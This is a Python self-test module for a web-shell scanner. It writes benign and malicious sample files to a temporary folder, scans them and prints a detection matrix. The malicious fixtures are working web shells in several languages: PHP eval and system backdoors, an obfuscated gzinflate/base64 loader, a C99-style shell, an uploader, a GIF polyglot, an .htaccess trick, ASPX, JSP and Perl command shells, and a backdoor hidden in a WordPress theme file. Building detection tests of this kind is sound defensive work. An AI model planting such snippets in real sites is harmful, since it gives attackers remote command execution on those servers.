from __future__ import annotations

import base64
import hashlib
import os
import shutil
import sys
import tempfile
import textwrap
import zlib
from pathlib import Path
from typing import Dict, Tuple

from .allowlist import Allowlist
from .colours import C, color, no_color
from .render import flagged_files, render_file_detail, render_posture
from .rules import select_packs
from .scanner import scan_tree
from .scoring import verdict_color
from .spinner import live_progress
from .ui import info, ok, print_header, section, table, warn

def _demo_corpus() -> Dict[str, Tuple[str, bytes]]:
    """Return {relative_path: (expectation, content)}; expectation = clean|bad."""
    b64 = lambda s: base64.b64encode(s.encode()).decode()
    gz64 = lambda s: base64.b64encode(zlib.compress(s.encode())[2:-4]).decode()
    rnd = base64.b64encode(hashlib.sha512(b"owl-demo").digest() * 4).decode()
    wp_lines = [
        "<?php",
        "/**",
        " * Theme functions and definitions",
        " * @package OwlTheme",
        " */",
        "function owltheme_setup() {",
        "    add_theme_support( 'title-tag' );",
        "    add_theme_support( 'post-thumbnails' );",
        "    register_nav_menus( array( 'primary' => __( 'Primary', 'owltheme' ) ) );",
        "}",
        "add_action( 'after_setup_theme', 'owltheme_setup' );",
        "",
        "function owltheme_scripts() {",
        "    wp_enqueue_style( 'owltheme-style', get_stylesheet_uri() );",
        "}",
        "add_action( 'wp_enqueue_scripts', 'owltheme_scripts' );",
        f"$owl_cache = '{rnd}';",
        "",
        "function owltheme_excerpt_length( $length ) {",
        "    return 20;",
        "}",
        "add_filter( 'excerpt_length', 'owltheme_excerpt_length', 999 );",
    ]
    corpus: Dict[str, Tuple[str, bytes]] = {
        # ── benign ────────────────────────────────────────────
        "index.php": ("clean", textwrap.dedent("""\
            <?php
            // Front controller
            require __DIR__ . '/config.php';
            $page = isset($_GET['p']) ? preg_replace('/[^a-z]/', '', $_GET['p']) : 'home';
            $allowed = ['home', 'about', 'contact'];
            if (!in_array($page, $allowed, true)) { $page = 'home'; }
            include __DIR__ . "/pages/{$page}.php";
            """).encode()),
        "config.php": ("clean", b"<?php\ndefine('SITE_NAME', 'Owl Demo');\ndefine('DEBUG', false);\n"),
        "pages/contact.php": ("clean", textwrap.dedent("""\
            <?php
            $name = htmlspecialchars($_POST['name'] ?? '', ENT_QUOTES, 'UTF-8');
            $msg  = htmlspecialchars($_POST['msg'] ?? '', ENT_QUOTES, 'UTF-8');
            if ($name && $msg) { echo "<p>Thanks, {$name}!</p>"; }
            ?>
            <form method="post"><input name="name"><textarea name="msg"></textarea></form>
            """).encode()),
        "app/hello.jsp": ("clean", b'<%@ page contentType="text/html" %>\n<h1>Hello <%= java.time.LocalDate.now() %></h1>\n'),
        "app/Default.aspx": ("clean", b'<%@ Page Language="C#" %>\n<html><body><h1>Welcome</h1></body></html>\n'),
        "static/site.css": ("clean", b"body{font-family:sans-serif;color:#222}\n"),
        "uploads/logo.png": ("clean", b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 4),
        "cgi-bin/status.py": ("clean", b"#!/usr/bin/env python3\nprint('Content-Type: text/plain\\n')\nprint('ok')\n"),
        # ── malicious fixtures ────────────────────────────────
        "uploads/2024/cache.php": ("bad", b"<?php @eval($_POST['owl']); ?>\n"),
        "wp-content/plugins/seo/class-loader.php": ("bad", (
            "<?php\nerror_reporting(0); @set_time_limit(0);\n"
            "eval(gzinflate(base64_decode('" + gz64('system($_GET["cmd"]); echo shell_exec($_REQUEST["x"]);')
            + "')));\n").encode()),
        "admin/.tools/c99.php": ("bad", (
            "<?php\n// !C99Shell v. 2.0\n$c99sh_sourcesurl = '';\nfunction c99_buff_prepare(){}\n"
            "if(isset($_POST['cmd'])){ echo '<pre>'.shell_exec($_POST['cmd']).'</pre>'; }\n"
            "echo ini_get('disable_functions');\n"
            "if(isset($_GET['del'])) unlink($_GET['del']);\n").encode()),
        "media/up.php": ("bad", (
            "<?php\nif(isset($_FILES['f'])){\n"
            "  move_uploaded_file($_FILES['f']['tmp_name'], './'.$_FILES['f']['name']);\n"
            "  echo 'Uploader By Owl-Demo: ok';\n}\n?>\n"
            "<form method=post enctype=multipart/form-data><input type=file name=f><input type=submit></form>\n").encode()),
        "images/avatar.gif": ("bad", b"GIF89a\x01\x00\x01\x00\x00\x00\x00;<?php system($_GET['c']); ?>\n"),
        "uploads/.htaccess": ("bad", b"AddType application/x-httpd-php .jpg .png\nphp_value auto_prepend_file /tmp/x.jpg\n"),
        "app/conn.aspx": ("bad", b'<%@ Page Language="Jscript"%><%eval(Request.Item["owl"],"unsafe");%>\n'),
        "app/cmd.jsp": ("bad", b'<%@ page import="java.io.*" %>\n<% Process p = Runtime.getRuntime().exec(request.getParameter("cmd")); %>\n'),
        "inc/legacy.php": ("bad", (
            "<?php\n$f = 'as'.'se'.'rt';\n"
            "$code = str_rot13('flfgrz($_TRG[\"p\"]);');\n"
            "preg_replace('/.*/e', $_REQUEST['x'], '');\n"
            "$k = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109);\n"
            "$k($_COOKIE['z']);\n").encode()),
        "cgi-bin/shell.pl": ("bad", b"#!/usr/bin/perl\nuse CGI;\nmy $q = CGI->new;\nmy $c = $q->param('c');\nprint `$c`;\nsystem($c);\n"),
        "wp-content/themes/owl/functions.php": ("bad", ("\n".join(wp_lines) + "\n").encode()),
        "logo.php.jpg": ("bad", b"\xff\xd8\xff\xe0<?php passthru($_REQUEST['q']); ?>"),
    }
    # island file gets a real sink too so the demo also shows taint+island
    k = "wp-content/themes/owl/functions.php"
    corpus[k] = ("bad", corpus[k][1] + (
        "@eval(base64_decode('" + b64('if(isset($_POST["owl"])){ assert($_POST["owl"]); }')
        + "'));\n").encode())
    return corpus

def run_demo(verbose: bool = True) -> int:
    """Write corpus to a private temp dir, scan, report detection, clean up."""
    tmp = Path(tempfile.mkdtemp(prefix="owebshell-demo-"))
    corpus = _demo_corpus()
    rc = 0
    try:
        for rel, (_, content) in corpus.items():
            p = tmp / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(content)
            os.chmod(p, 0o640)
        if verbose:
            print_header("Self-Test — Demo Corpus")
            info(f"Wrote {len(corpus)} sample files to {tmp}")
            info("Samples are inert text fixtures; nothing is executed or served.")
        rep = scan_tree(str(tmp), select_packs("all"), Allowlist(),
                        progress=live_progress(verbose and sys.stderr.isatty() and not no_color()))
        by_path = {f["path"]: f for f in rep["files"]}
        rows = []
        tp = fn = fp = tn = 0
        for rel, (exp, _) in corpus.items():
            f = by_path.get(rel)
            score = f["score"] if f else 0
            verdict = f["verdict"] if f else "clean"
            flagged = score >= 25
            if exp == "bad" and flagged:
                tp += 1; res = color("DETECTED", C.GREEN)
            elif exp == "bad":
                fn += 1; res = color("MISSED", C.RED + C.BOLD)
            elif flagged:
                fp += 1; res = color("FALSE+", C.ORANGE)
            else:
                tn += 1; res = color("clean ✔", C.GREEN)
            rows.append([rel, exp, color(f"{score:>3}", verdict_color(verdict)),
                         color(verdict, verdict_color(verdict)), res,
                         (f["findings"][0]["rule"] if f and f["findings"] else "-")])
        if verbose:
            section("Detection matrix")
            table(["Sample", "Expect", "Score", "Verdict", "Result", "Top rule"], rows, max_col=44)
            render_posture(rep)
            worst = flagged_files(rep)[:3]
            for f in worst:
                render_file_detail(f, show_fix=False)
        total_bad = tp + fn
        total_ok = tn + fp
        print()
        msg = (f"Self-test: {tp}/{total_bad} malicious samples detected, "
               f"{tn}/{total_ok} benign samples clean, {fp} false positive(s).")
        if fn == 0 and fp == 0:
            ok(msg)
        else:
            warn(msg); rc = 1
        info(f"Posture of demo tree: {rep['posture']['grade']} ({rep['posture']['score']}/100)")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
        if verbose:
            info(f"Cleaned up {tmp}")
    return rc
